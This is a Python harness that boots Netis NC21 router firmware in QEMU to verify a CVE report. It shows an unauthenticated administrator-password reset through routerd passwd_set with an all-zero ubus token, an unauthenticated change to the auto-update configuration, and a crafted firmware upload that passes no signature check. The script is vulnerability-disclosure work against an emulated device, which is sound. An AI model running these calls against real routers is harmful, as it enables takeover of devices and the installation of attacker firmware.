#!/usr/bin/env python3
"""Full-system QEMU verification for the Netis NC21 (B08-29) CVE report (second driver).

Boots the vendor rootfs ONCE (qemu-system-mipsel, malta kernel, live harness = same calls as
tools/emu/emu_boot_probe.py). The guest steps are small shell scripts that are fetched by the guest
over the QEMU slirp network (10.0.2.2 -> host loopback file server) and executed with the vendor's
own busybox. Every command and its raw output is appended to the transcript.

usage: emu_verify2.py <rootfs> <share_dir> <transcript> <out.json>
"""
import json, sys, time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from vm_session import Runtime  # noqa: E402

rootfs, share, transcript, out_json = sys.argv[1:5]
share = Path(share)
ZERO = "0" * 32
NEWPW = "PoC-Passw0rd-123"

G = {}  # guest step scripts


def step(name, body):
    G[name] = body


step("s00_fetch", """ip addr show eth0 | grep "inet " | cut -c1-60
route | head -4
mkdir -p /tmp/gs; cd /tmp/gs
for n in __NAMES__; do wget -q -O /tmp/gs/$n.sh http://192.168.0.2:$PORT/gs/$n.sh || echo "fetch $n FAILED"; done
ls /tmp/gs | tr '\\n' ' '; echo
echo "--- test images:"
cd /tmp
for f in official restamped crafted_fwtool crafted_full no_metadata; do
  wget -q -O /tmp/$f.bin http://192.168.0.2:$PORT/$f.bin
  echo "$f.bin: wget rc=$?"
done
md5sum /tmp/*.bin
""")

step("s01_env", """uname -a
echo "--- every fwtool/usign/signature reference on the update path (sysupgrade, lib/upgrade/*, cgi-bin/upgrade):"
grep -nE 'fwtool|usign|signif|signature' /sbin/sysupgrade /lib/upgrade/*.sh /www/cgi-bin/upgrade | cut -c1-150
echo "--- files in sbin/lib/usr/bin/usr/sbin/etc/www/cgi-bin that contain a firmware signature check pattern:"
grep -rlE 'fwtool -s|fwtool -S|fwtool_check_signature|sysupgrade\\.sig' /sbin /lib /usr/bin /usr/sbin /etc /www/cgi-bin 2>/dev/null
echo "grep rc=$?  (1 = no file contains such a check)"
echo "--- the only 'usign -V' user in the whole rootfs:"
grep -rlE 'usign -V' /sbin /lib /usr/bin /usr/sbin /etc /www/cgi-bin 2>/dev/null
""")

step("s02_board", """mkdir -p /tmp/sysinfo
echo nc21 > /tmp/sysinfo/board_name
echo "board_name=$(cat /tmp/sysinfo/board_name)   (real device: /lib/ramips.sh ramips_board_detect; etc/board.d/02_network defines 'nc21')"
""")

step("s03_checks", """for f in official restamped crafted_fwtool crafted_full no_metadata; do
  echo "=== sysupgrade -T /tmp/$f.bin"
  sysupgrade -T /tmp/$f.bin
  echo "rc=$?"
done
""")

step("s04_trace", """echo "--- sh -x /sbin/sysupgrade -T /tmp/crafted_fwtool.bin   (only the check-related lines are shown)"
sh -x /sbin/sysupgrade -T /tmp/crafted_fwtool.bin 2>&1 | grep -E 'sysupgrade_image_check=|fwtool -q|json_load|^\+ device=|json_select|\[ nc21 = |json_get_var dev|platform_check_image|get_magic_long|^\+ magic=|\[ 27051956|return 0$|exit 0$' | cut -c1-120 | head -40
echo "--- metadata the vendor fwtool extracts from the crafted image:"
fwtool -q -i /tmp/meta.crafted /tmp/crafted_fwtool.bin; cat /tmp/meta.crafted; echo "fwtool -i rc=$?"
""")

step("s05_writable", """mount -o remount,rw / 2>&1
mount -o remount,rw /etc 2>&1
touch /etc/.wtest 2>&1 && echo "/etc remounted read-write in the emulator (harness ships it ro)" && rm -f /etc/.wtest
touch /usr/share/rpcd/acl.d/.wtest 2>&1 && echo "/usr/share/rpcd/acl.d writable" && rm -f /usr/share/rpcd/acl.d/.wtest
""")

step("s06_firstboot", """echo "--- first boot, vendor's own scripts: /bin/board_detect ; /bin/config_generate ; /etc/uci-defaults/* (/etc/init.d/boot:44-45)"
sh /bin/board_detect 2>&1 | tail -2
sh /bin/config_generate 2>&1 | tail -2
echo nc21 > /tmp/sysinfo/board_name
echo "--- /etc/config/system:"; cat /etc/config/system 2>&1 | head -20
cd /etc/uci-defaults && for f in *; do
  ( . ./$f ) >/tmp/ud_$f.log 2>&1 &
  p=$!; i=0
  while kill -0 $p 2>/dev/null && [ $i -lt 8 ]; do sleep 1; i=$((i+1)); done
  kill -0 $p 2>/dev/null && { kill $p 2>/dev/null; echo "uci-defaults $f: still running after ${i}s, killed"; }
  wait $p 2>/dev/null; r=$?; [ $r -ne 0 ] && echo "uci-defaults $f rc=$r: $(tail -1 /tmp/ud_$f.log | cut -c1-100)"
done
echo "uci-defaults finished"
echo "--- state after first boot:  initialized / admin / passwd:"
echo "initialized=$(uci -q get system.@system[0].initialized)"
echo "admin=$(uci -q get system.@system[0].admin)"
echo "passwd=$(uci -q get system.@system[0].passwd)"
echo "--- rpcd ACL files:"; md5sum /usr/share/rpcd/acl.d/*; ls -l /usr/share/rpcd/acl.d/
echo "passwd_set allowed in active unauthenticated ACL: $(grep -c passwd_set /usr/share/rpcd/acl.d/unauthenticated.json)"
""")

step("s07_stack", """/sbin/ubusd >/tmp/ubusd.log 2>&1 &
sleep 1
/sbin/rpcd >/tmp/rpcd.log 2>&1 &
sleep 1
/usr/bin/routerd >/tmp/routerd.log 2>&1 &
sleep 3
killall uhttpd 2>/dev/null
sleep 1
(cd /www && /usr/sbin/uhttpd -f -h /www -p 0.0.0.0:80 -u /ubus >/tmp/uhttpd.log 2>&1 &)
sleep 3
ps | grep -E 'ubusd|rpcd|routerd|uhttpd' | grep -v grep | cut -c1-90
echo "--- ubus list:"; ubus list
echo "--- routerd object:"; ubus -v list routerd 2>&1 | head -14
echo "--- uhttpd log:"; cat /tmp/uhttpd.log
echo "--- rpcd log:"; tail -4 /tmp/rpcd.log
echo "--- routerd log:"; tail -4 /tmp/routerd.log
""")

step("s08_state", """echo "--- state after the unauthenticated passwd_set call:"
echo "initialized=$(uci -q get system.@system[0].initialized)"
echo "admin=$(uci -q get system.@system[0].admin)"
echo "passwd=$(uci -q get system.@system[0].passwd)"
echo "--- rpcd ACL files:"; md5sum /usr/share/rpcd/acl.d/*; ls -l /usr/share/rpcd/acl.d/
echo "passwd_set allowed in active unauthenticated ACL: $(grep -c passwd_set /usr/share/rpcd/acl.d/unauthenticated.json)"
echo "--- routerd log:"; tail -6 /tmp/routerd.log
echo "--- /etc/passwd, /etc/shadow (admin):"; grep "^admin" /etc/passwd /etc/shadow
""")

step("s09_final", """echo "--- what www/cgi-bin/upgrade accepted and handed to 'sysupgrade -F -c' (/tmp/system.img):"
ls -l /tmp/system.img 2>&1
md5sum /tmp/system.img 2>&1
echo "md5 of crafted_fwtool.bin as computed on the host: __MD5C__"
echo "--- processes started by the CGI after the check passed:"
ps | grep -E 'sysupgrade|mtd' | grep -v grep | cut -c1-110
echo "--- guest console log (last lines):"
dmesg | tail -3 | cut -c1-120
""")

import hashlib
MD5C = hashlib.md5(open(share / "crafted_fwtool.bin","rb").read()).hexdigest()
for k in G: G[k] = G[k].replace("__MD5C__", MD5C)
step("s10_auto", """echo '--- auto_update config now:'; uci show auto_update
echo '--- strings of lib/apps/auto_update.so (the cloud auto-updater that this switch enables):'
strings /lib/apps/auto_update.so | grep -E 'no-check-certificate|sysupgrade -c|md5_checksum|nowifi.cn' | cut -c1-120
""")
step("s11_initialized", """echo "--- simulate the end of the setup wizard: uci set system.@system[0].initialized=1 ; uci commit system"
uci set system.@system[0].initialized=1
uci commit system
sleep 3
echo "initialized=$(uci -q get system.@system[0].initialized)"
echo "--- rpcd ACL files:"; md5sum /usr/share/rpcd/acl.d/*; ls -l /usr/share/rpcd/acl.d/
echo "passwd_set allowed in active unauthenticated ACL: $(grep -c passwd_set /usr/share/rpcd/acl.d/unauthenticated.json)"
echo "--- ubus_rpc_sessionacl_file_owner: $(ls -l /usr/share/rpcd/acl.d/unauthenticated.json)"
""")
step("s13_init_first", """echo "--- device that already finished setup: initialized=1 is committed BEFORE routerd starts"
uci set system.@system[0].initialized=1
uci commit system
echo "initialized=$(uci -q get system.@system[0].initialized)"
echo "--- unauthenticated ACL before routerd start:"; md5sum /usr/share/rpcd/acl.d/unauthenticated.json
""")
step("s14_acl", """sleep 4
echo "--- unauthenticated ACL after routerd start:"; md5sum /usr/share/rpcd/acl.d/*; ls -l /usr/share/rpcd/acl.d/
echo "passwd_set allowed in active unauthenticated ACL: $(grep -c passwd_set /usr/share/rpcd/acl.d/unauthenticated.json)"
echo "--- routerd log:"; tail -6 /tmp/routerd.log
echo "--- admin / passwd:"; echo "admin=$(uci -q get system.@system[0].admin) passwd=$(uci -q get system.@system[0].passwd)"
""")
names = list(G)
gs = share / "gs"
gs.mkdir(parents=True, exist_ok=True)

rt = Runtime(rootfs, transcript, str(share))
phase = sys.argv[5] if len(sys.argv) > 5 else "A"
for n in names:
    body = G[n].replace("__NAMES__", " ".join(names)).replace("$PORT", str(rt.port))
    (gs / (n + ".sh")).write_text(body)
results = {"phase": phase, "steps": {}}
NEWPW2 = "Second-Try-456"


def run_step(n, to=150):
    if n == "s00_fetch":
        cmd = "wget -q -O /tmp/gs.sh http://192.168.0.2:%d/gs/s00_fetch.sh && sh /tmp/gs.sh" % rt.port
        to = 300
    else:
        cmd = "sh /tmp/gs/%s.sh" % n
    rc, out = rt.g(cmd, timeout=to, title=n, subst=False)
    results["steps"]["%s:%s" % (phase, n)] = out
    return rc, out


def do_login(user, pw, idx, title):
    r = rt.ubus(ZERO, "session", "login", {"username": user, "password": pw}, idx=idx, title=title)
    try:
        return r["result"][1]["ubus_rpc_session"], r
    except Exception:
        return None, r


try:
    rt.log("== Netis NC21 (B08-29) full-system emulation, phase %s — arch=%s; vendor rootfs (squashfs from the firmware) booted as initramfs with the Debian 4.19.0-21-4kc-malta kernel; vendor uhttpd/rpcd/routerd/ubusd binaries run unmodified ==" % (phase, rt.arch))
    if phase == "A":
        for n in ("s00_fetch", "s01_env", "s02_board", "s03_checks", "s04_trace", "s05_writable", "s06_firstboot", "s07_stack"):
            run_step(n, 300 if n in ("s06_firstboot",) else 150)
        r = rt.ubus(ZERO, "session", "access", {"object": "system", "function": "upgrade"}, idx=1,
                    title="BASELINE: session access (system/upgrade) with the all-zero unauthenticated session token")
        results["access_before"] = r
        r = rt.ubus(ZERO, "routerd", "login_name_get", {}, idx=2, title="routerd login_name_get with the all-zero token (no credentials sent)")
        results["login_name_get"] = r
        user = "admin"
        try:
            user = r["result"][1].get("name") or "admin"
        except Exception:
            pass
        user = user or "admin"
        results["user"] = user
        r = rt.ubus(ZERO, "routerd", "passwd_set", {"user": user, "pwd": NEWPW}, idx=3,
                    title="PoC 1: routerd passwd_set with the all-zero token (unauthenticated) -> sets the administrator password")
        results["passwd_set_unauth"] = r
        run_step("s08_state")
        r = rt.ubus(ZERO, "routerd", "passwd_set", {"user": user, "pwd": NEWPW2}, idx=4,
                    title="SECOND unauthenticated passwd_set with another password")
        results["passwd_set_unauth_second"] = r
        run_step("s08_state")
        sid = None
        for attempt, pw in ((1, NEWPW2), (2, NEWPW)):
            if attempt == 2:
                rt.g("killall rpcd 2>/dev/null; sleep 1; /sbin/rpcd >/tmp/rpcd.log 2>&1 & sleep 2; echo 'rpcd restarted'", timeout=30, title="restart rpcd, then retry", subst=False)
            sid, r = do_login(user, pw, 5 + attempt, title="session login as %s / %s (the password set by the unauthenticated call)" % (user, pw))
            results["login_%d" % attempt] = r
            if sid:
                results["login_password"] = pw
                break
        results["sid_obtained"] = bool(sid)
        if sid:
            results["sid"] = sid
            r = rt.ubus(sid, "session", "access", {"object": "system", "function": "upgrade"}, idx=8,
                        title="session access (system/upgrade) with the session obtained in the previous step -> what www/cgi-bin/upgrade:69 tests")
            results["access_after"] = r
        r = rt.ubus(ZERO, "uci", "set", {"config": "auto_update", "section": "control", "values": {"allow": "1"}}, idx=9,
                    title="PoC 2: unauthenticated 'uci set auto_update.control.allow=1' through /ubus with the zero token")
        results["uci_set_auto_update_unauth"] = r
        run_step("s10_auto")
        run_step("s11_initialized")
        r = rt.ubus(ZERO, "routerd", "passwd_set", {"user": user, "pwd": "Third-Try-789"}, idx=12,
                    title="unauthenticated passwd_set AFTER the device has been marked initialized")
        results["passwd_set_unauth_initialized"] = r
        rt.http("GET", "/cgi-bin/upgrade", title="GET /cgi-bin/upgrade (vendor test page)")
        rt.http("POST", "/cgi-bin/upgrade?sid=" + ZERO, {}, "", title="POST /cgi-bin/upgrade with the zero token and no session (expect result 6 = permission denied)")
    elif phase == "C":
        for n in ("s00_fetch", "s02_board", "s05_writable", "s06_firstboot", "s13_init_first", "s07_stack", "s14_acl"):
            run_step(n, 300 if n in ("s06_firstboot",) else 150)
        r = rt.ubus(ZERO, "routerd", "passwd_set", {"user": "admin", "pwd": NEWPW}, idx=3,
                    title="unauthenticated passwd_set on a device whose setup was completed (initialized=1 before boot)")
        results["passwd_set_unauth_initialized_boot"] = r
        r = rt.ubus(ZERO, "uci", "set", {"config": "auto_update", "section": "control", "values": {"allow": "1"}}, idx=4,
                    title="unauthenticated uci set auto_update.control.allow=1 (zero token)")
        results["uci_set_unauth"] = r
        r = rt.ubus(ZERO, "uci", "commit", {"config": "auto_update"}, idx=5, title="unauthenticated uci commit auto_update (zero token)")
        results["uci_commit_unauth"] = r
        r = rt.ubus(ZERO, "uci", "get", {"config": "auto_update"}, idx=6, title="unauthenticated uci get auto_update (zero token)")
        results["uci_get_unauth"] = r
        r = rt.ubus(ZERO, "session", "access", {"object": "system", "function": "upgrade"}, idx=7, title="unauthenticated session access system/upgrade")
        results["access_unauth"] = r
        run_step("s10_auto")
    else:
        for n in ("s00_fetch", "s02_board", "s03_checks", "s05_writable", "s06_firstboot", "s07_stack"):
            run_step(n, 300 if n in ("s06_firstboot",) else 150)
        r = rt.ubus(ZERO, "routerd", "passwd_set", {"user": "admin", "pwd": NEWPW}, idx=3,
                    title="PoC 1: routerd passwd_set with the all-zero token (unauthenticated) -> sets the administrator password")
        results["passwd_set_unauth"] = r
        sid = None
        for attempt, pw in ((1, NEWPW), (2, NEWPW2)):
            sid, r = do_login("admin", pw, 5 + attempt, title="session login admin / %s" % pw)
            results["login_%d" % attempt] = r
            if sid:
                break
        results["sid_obtained"] = bool(sid)
        if sid:
            r = rt.ubus(sid, "session", "access", {"object": "system", "function": "upgrade"}, idx=8, title="session access (system/upgrade) with this session")
            results["access_after"] = r
        rt.g("(sleep 3; for i in 1 2 3 4 5 6 7 8; do echo \"--- +$((i*2))s:\"; ps | grep -E 'sysupgrade|mtd|ramfs' | grep -v grep | cut -c1-100; sleep 2; done) > /tmp/sysup.log 2>&1 &\necho monitor started", timeout=20, title="start a process monitor in the guest (the flash stage redirects its own output to /dev/null)", subst=False)
        img = open(share / "crafted_fwtool.bin", "rb").read()
        body = (b"--X\r\nContent-Disposition: form-data; name=\"file1\"; filename=\"crafted_fwtool.bin\"\r\n"
                b"Content-Type: application/octet-stream\r\n\r\n" + img + b"\r\n--X--\r\n")
        t1 = time.time()
        try:
            r = rt.http("POST", "/cgi-bin/upgrade?sid=" + (sid or ZERO), {"Content-Type": "multipart/form-data; boundary=X"}, body, timeout=240,
                        title="FINAL: POST /cgi-bin/upgrade?sid=<admin session> file1=crafted_fwtool.bin (%d bytes). The CGI runs 'sysupgrade -q -T /tmp/system.img'; result 0 = image accepted, then 'sysupgrade -F -c' is started (www/cgi-bin/upgrade:97-104)" % len(img))
            results["cgi_upload"] = r[:400]
        except Exception as e:
            rt.log("[upload exception] %s: %s" % (type(e).__name__, e))
        results["cgi_upload_seconds"] = round(time.time() - t1, 1)
        try:
            run_step("s09_final", 40)
        except Exception as e:
            rt.log("[s09 exception] %s" % e)
        time.sleep(10)
        try:
            rt.g("cat /tmp/sysup.log 2>&1 | head -40", timeout=20, title="s12_monitor: processes started by the CGI after the image was accepted", subst=False)
        except Exception as e:
            rt.log("[monitor exception] %s: %s" % (type(e).__name__, str(e)[-300:]))
        try:
            rt.log("\n### [console] last 2500 chars captured from the guest serial console after the upload:\n" + (getattr(rt.rt.vm, "_serial_rx", "") or "")[-2500:])
        except Exception as e:
            rt.log("[console exception] %s" % e)
    rt.log("\n== done (%s) ==" % phase)
except Exception:
    import traceback
    rt.log("[FATAL] " + traceback.format_exc()[-1500:])
finally:
    rt.close()
    if out_json:
        open(out_json, "w").write(json.dumps(results, indent=1))
